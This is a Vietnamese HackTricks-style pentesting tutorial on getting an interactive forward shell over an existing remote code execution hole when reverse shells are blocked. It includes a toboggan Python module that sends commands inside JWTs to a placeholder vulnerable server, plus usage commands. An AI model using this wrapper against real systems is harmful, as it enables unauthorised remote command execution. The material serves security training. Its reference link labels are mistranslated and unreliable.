# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Chuyển tiếp shell qua kênh RCE hiện có

{{#include ../banners/hacktricks-training.md}}


Khi có RCE nhưng shell ngược bị tường lửa, NAT hoặc bộ lọc lưu lượng đi ra chặn, một shell chuyển tiếp qua kênh RCE có thể cung cấp phiên tương tác bán phần.<sup>[[1]](#references)</sup>

Một công cụ được khuyên dùng cho mục đích này là [toboggan](https://github.com/n3rada/toboggan.git), công cụ bọc một chức năng thực thi lệnh trong một phiên tương tác.<sup>[[1]](#references)</sup>

Để dùng toboggan, hãy tạo một mô-đun Python phù hợp với ngữ cảnh RCE trên hệ thống mục tiêu; giao diện mô-đun yêu cầu hàm `execute(command, timeout)` trả về đầu ra của lệnh.<sup>[[1]](#references)</sup> Ví dụ: một mô-đun tên `nix.py` có thể được cấu trúc như sau:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Chạy mô-đun bằng cú pháp dòng lệnh hiện tại của toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Thao tác này khởi chạy phiên tương tác. Với backend Burp Suite tích hợp sẵn, hãy dùng `toboggan --request burp_request.xml`; với backend bọc lệnh, hãy dùng `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Một lựa chọn khác là phần triển khai shell chuyển tiếp [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell) của `IppSec`.<sup>[[2]](#references)</sup>

Bạn cần chỉnh sửa những phần sau:<sup>[[2]](#references)</sup>

- URL của máy chủ dễ bị tấn công
- Tiền tố và hậu tố của payload (nếu có)
- Cách gửi payload (tiêu đề? dữ liệu? thông tin bổ sung?)

Sau đó, bạn có thể **gửi lệnh** hoặc dùng lệnh **`upgrade`** để có PTY đầy đủ; phần triển khai thăm dò đầu ra với khoảng thời gian xấp xỉ 1,3 giây.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [xe trượt tuyết](https://github.com/n3rada/toboggan)
- [2] [shell ngược](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
